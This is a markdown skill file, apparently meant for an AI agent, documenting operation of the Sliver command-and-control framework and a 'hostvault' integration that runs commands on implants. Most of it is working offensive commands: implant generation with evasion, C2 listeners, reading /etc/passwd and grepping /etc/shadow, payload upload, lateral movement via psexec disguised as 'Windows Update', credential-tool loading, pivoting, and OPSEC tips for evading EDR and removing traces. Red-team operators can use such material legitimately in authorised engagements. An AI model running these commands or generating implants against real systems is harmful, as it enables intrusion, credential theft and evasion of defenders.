---
name: sliver-c2
description: Sliver C2 framework skill — server setup, operator management, listeners, implant generation, session/beacon tasking, armory, and hostvault integration. Load when working with sliver-server, sliver-client, implant generation, C2 infrastructure, or the hostvault Sliver import/client code.
sources: operator_experience
---

# Sliver C2 — Server + Client Skill

Covers: server lifecycle, multiplayer ops, listeners, implant generation, session/beacon tasking, armory, and hostvault integration.

---

## Server

### Install / Upgrade

```bash
# Latest release (Linux/macOS)
curl https://sliver.sh/install | sudo bash

# Specific version
SLIVER_VERSION=v1.5.42
curl -L https://github.com/BishopFox/sliver/releases/download/${SLIVER_VERSION}/sliver-server_linux -o /usr/local/bin/sliver-server
chmod +x /usr/local/bin/sliver-server
```

### Start / Stop

```bash
sliver-server          # interactive console (single operator)
sliver-server daemon   # daemonize (background, default :31337)
sliver-server daemon --host 0.0.0.0 --port 31337 --lport 8888

# systemd unit (auto-generated)
sliver-server systemd-install --user sliver --save /etc/systemd/system/sliver.service
systemctl enable --now sliver

# stop daemon
systemctl stop sliver
# or kill the process
```

### Multiplayer — Operator Management

Run from inside `sliver-server` console or via `--batch`:

```
# Inside sliver-server console
multiplayer          # enable multiplayer mode (required before adding operators)
new-operator --name redteam --lhost <C2_IP>   # generates redteam_<C2_IP>.cfg
new-operator --name staging --lhost 10.0.0.5 --lport 31337 --save /tmp/

# List operators
operators

# Kick operator
kick-operator --name redteam
```

Distribute the `.cfg` file to operators. They place it in `~/.sliver-client/configs/`.

### Server Config

Default: `~/.sliver/configs/server.json`

```json
{
  "daemon_config": {
    "host": "0.0.0.0",
    "port": 31337
  },
  "logs": {
    "level": 4,
    "grpc_unary_payloads": false,
    "grpc_stream_payloads": false,
    "tls_key_logger": false
  }
}
```

---

## Client

### Connect

```bash
# Auto-detect single config in ~/.sliver-client/configs/
sliver-client

# Explicit config
sliver-client --config ~/.sliver-client/configs/operator_10.0.0.5.cfg

# Non-interactive (rc script)
sliver-client console --config <cfg> --rc <rc_file>
```

### Config Location

```
~/.sliver-client/configs/<name>.cfg     # operator configs
$SLIVER_CONFIG_DIR/                      # override via env
```

### RC File (batch mode)

```bash
cat > /tmp/sliver.rc <<'EOF'
beacons
sessions
exit
EOF
sliver-client console --config ops.cfg --rc /tmp/sliver.rc
```

---

## Listeners

Start from inside `sliver-server` or `sliver-client` console.

### mTLS (default, recommended)

```
mtls                              # default port 8888
mtls --lport 443
mtls --lhost 0.0.0.0 --lport 8888
jobs                              # verify listener is running
```

### WireGuard

```
wg                   # UDP 51820
wg --lport 51820 --nport 8889 --key-port 1337
```

### HTTP / HTTPS

```
http --lport 80
https --lport 443
https --domain c2.example.com --lport 443 --lets-encrypt
https --domain c2.example.com --website decoy-site
```

Custom C2 profiles (domain fronting, redirectors):

```
https --domain cdn.example.com --lport 443 --long-poll-timeout 90 --long-poll-jitter 30
```

### DNS

```
dns --domains c2.example.com --lport 53
```

### Job Management

```
jobs             # list all listeners
jobs --kill 1   # stop listener by ID
jobs --kill-all
```

---

## Implant Generation

### Session Implant (interactive)

```
generate --mtls <C2_IP>:8888 --os windows --arch amd64 --format exe --save /tmp/
generate --mtls <C2_IP>:8888 --os linux --arch amd64 --format elf
generate --mtls <C2_IP>:8888 --os darwin --arch arm64 --format macho
```

### Beacon Implant (async)

```
generate beacon --mtls <C2_IP>:8888 --seconds 60 --jitter 30 --os windows --arch amd64
generate beacon --http https://c2.example.com --seconds 30 --os linux
```

### Format Options

| Flag | Output |
|------|--------|
| `--format exe` | PE executable (Windows default) |
| `--format shellcode` | Raw shellcode (Windows only) |
| `--format dll` | DLL (Windows) |
| `--format service` | Windows service binary |
| `--format shared` | .so/.dylib |
| `--format elf` | Linux ELF |
| `--format macho` | macOS Mach-O |

### Common Flags

```
--skip-symbols          # smaller binary, faster compile
--evasion               # enable evasion features (obfuscated strings, etc.)
--debug                 # verbose implant logging
--name BEACON_NAME      # set implant name
--canary-domains        # DNS canary domains for detection
--limit-hostname        # lock to hostname
--limit-username        # lock to username
--limit-datetime        # kill switch datetime
--seconds 60 --jitter 30  # beacon interval/jitter
```

### Profiles (reusable generate configs)

```
profiles new --profile-name win-mtls --mtls <C2_IP>:8888 --os windows --arch amd64 --format exe --evasion
profiles generate --profile-name win-mtls --save /tmp/
profiles                   # list profiles
```

### Implant List

```
implants                   # all generated implants
implants --filter beacon   # beacons only
```

---

## Sessions & Beacons

### List

```
sessions         # active interactive sessions
beacons          # async beacons
use <ID>         # interact with session/beacon (tab-complete)
use              # interactive picker
```

### Session Commands (interactive)

```
# In a session
whoami
getuid
getgid
hostname
pwd
ls
ls /tmp
cd /var/www
cat /etc/passwd
download /etc/passwd /tmp/passwd.txt
upload /tmp/payload.exe C:\\Windows\\Temp\\svc.exe
execute --timeout 30 -- /bin/bash -c "id"
shell                        # interactive shell (pty)
```

### Beacon Tasking (async)

Same commands as sessions — tasks queue and run on next check-in:

```
# In a beacon
whoami         # queued
tasks          # show pending/completed tasks
tasks fetch    # fetch completed task results
tasks cancel   # cancel pending task
```

### Process Operations

```
ps                           # process list
migrate --pid 1234           # migrate into process (Windows)
getpid
getsid
getenv
setenv --env-var KEY --env-val VALUE
```

### Filesystem

```
ls --filter *.exe C:\\Users
mkdir C:\\Temp\\staging
rm C:\\Temp\\old.exe
cp src dst
mv src dst
chmod 0755 /tmp/payload
chown root /tmp/payload
grep --pattern "password" /etc/shadow
```

### Network

```
netstat
ifconfig
arp
```

### Lateral Movement

```
psexec --hostname TARGET --service-name svc --service-desc "Windows Update" --executable /tmp/implant.exe
wmiexec --hostname TARGET --username admin --password P@ss --process "cmd.exe /c whoami"
dcomexec --hostname TARGET --method MMC20
```

### Pivoting

```
# SOCKS5 proxy
socks5 start --host 127.0.0.1 --port 1080
socks5 stop --id 1

# TCP pivot listener (on implant)
pivots tcp --bind 0.0.0.0:9090
# Connect second implant through pivot
generate --tcp-pivot <PIVOT_IP>:9090 ...
```

### Portforward

```
portfwd add --remote 10.10.10.5:445
portfwd ls
portfwd rm --id 1
```

---

## Execute-Assembly / In-Memory Loading

### .NET Assembly

```
execute-assembly /tmp/Rubeus.exe hash /password:P@ssw0rd
execute-assembly --in-process /tmp/Seatbelt.exe -group=all
```

### Sideload (reflective DLL / SO)

```
sideload /tmp/inject.dll               # reflective DLL
sideload /tmp/inject.so --export run   # Linux .so
```

### Spawn DLL

```
spawndll /tmp/payload.dll entryPoint
```

---

## Armory (Extensions & Aliases)

```
armory                     # list available packages
armory install rubeus
armory install all         # install everything
armory update

# After install, aliases are available as top-level commands
rubeus hash /password:P@ssw0rd
sharpup audit
```

---

## Certificates & mTLS Detail

Sliver uses per-operator mTLS with auto-generated CA. Server cert is at:
`~/.sliver/certs/`

Regenerate (nuke + repave):
```bash
rm -rf ~/.sliver/certs
sliver-server   # regenerates on startup
```

---

## Hostvault Integration

### Existing code paths

| File | Exports | Purpose |
|------|---------|---------|
| `src/core/sliver/client.ts` | `resolveSliverConfig`, `implantArgv`, `pingImplant`, `execImplant`, `runShell`, `shellArgv` | Run commands against implants |
| `src/core/import/sliver.ts` | `listSliverConfigs`, `parseSliverOutput`, `fetchSliverHosts` | Parse `beacons`/`sessions` output into `CsvHost[]` |

### Fetch and import hosts

```ts
import { fetchSliverHosts } from './src/core/import/sliver'

// auto-detect config, parse beacons + sessions
const hosts = fetchSliverHosts()

// explicit config + binary
const hosts = fetchSliverHosts({ config: '/path/to/ops.cfg', binary: '/usr/local/bin/sliver-client', timeoutMs: 45000 })
```

### Run command on implant

```ts
import { execImplant, pingImplant } from './src/core/sliver/client'

const ping = pingImplant('a1b2c3d4', { config: 'ops.cfg' })
// { ok: true, output: '...', ms: 42 }

const result = execImplant('a1b2c3d4', ['whoami'], { config: 'ops.cfg' })
// { ok: true, output: 'nt authority\\system' }

// shell string with spaces → runs via /bin/sh -c
const result = execImplant('a1b2c3d4', ['cat /etc/passwd | head -5'])
```

### Interactive shell (CLI only)

```ts
import { runShell } from './src/core/sliver/client'
await runShell('a1b2c3d4', { config: 'ops.cfg' })
```

### Config resolution

```ts
import { resolveSliverConfig } from './src/core/sliver/client'

// throws if 0 or >1 configs (no --config given)
const cfg = resolveSliverConfig()          // auto
const cfg = resolveSliverConfig('./ops.cfg')  // explicit
```

### SLIVER_CONFIG_DIR env override

`listSliverConfigs()` and `resolveSliverConfig()` both respect `process.env.SLIVER_CONFIG_DIR`. Default: `~/.sliver-client/configs/`.

---

## Troubleshooting

| Symptom | Fix |
|---------|-----|
| `No sliver configs in ~/.sliver-client/configs` | Copy operator `.cfg` file there, or set `SLIVER_CONFIG_DIR` |
| `Multiple sliver configs — pick one with --config` | Pass explicit `--config` flag or `opts.config` |
| `sliver ping failed: deadline exceeded` | Implant dead/unreachable; check listener + implant health |
| mTLS handshake error | Server and config certs mismatch; regenerate operator config |
| `[DEAD]` in beacon list | Beacon missed too many check-ins; `kill` the entry |
| Compile timeout | Use `--skip-symbols`; first compile downloads toolchain (slow) |

---

## OPSEC Notes

- Rotate implant names per op — default names are memorable and appear in logs.
- `--evasion` enables Garble (string obfuscation); combine with custom C2 profiles.
- DNS listeners leave DNS logs at every resolver hop; prefer mTLS/HTTPS with redirectors.
- `execute-assembly --in-process` avoids spawning a child process (lower EDR signal).
- Delete generated implants from server after staging: `rm implants --id <id>`.
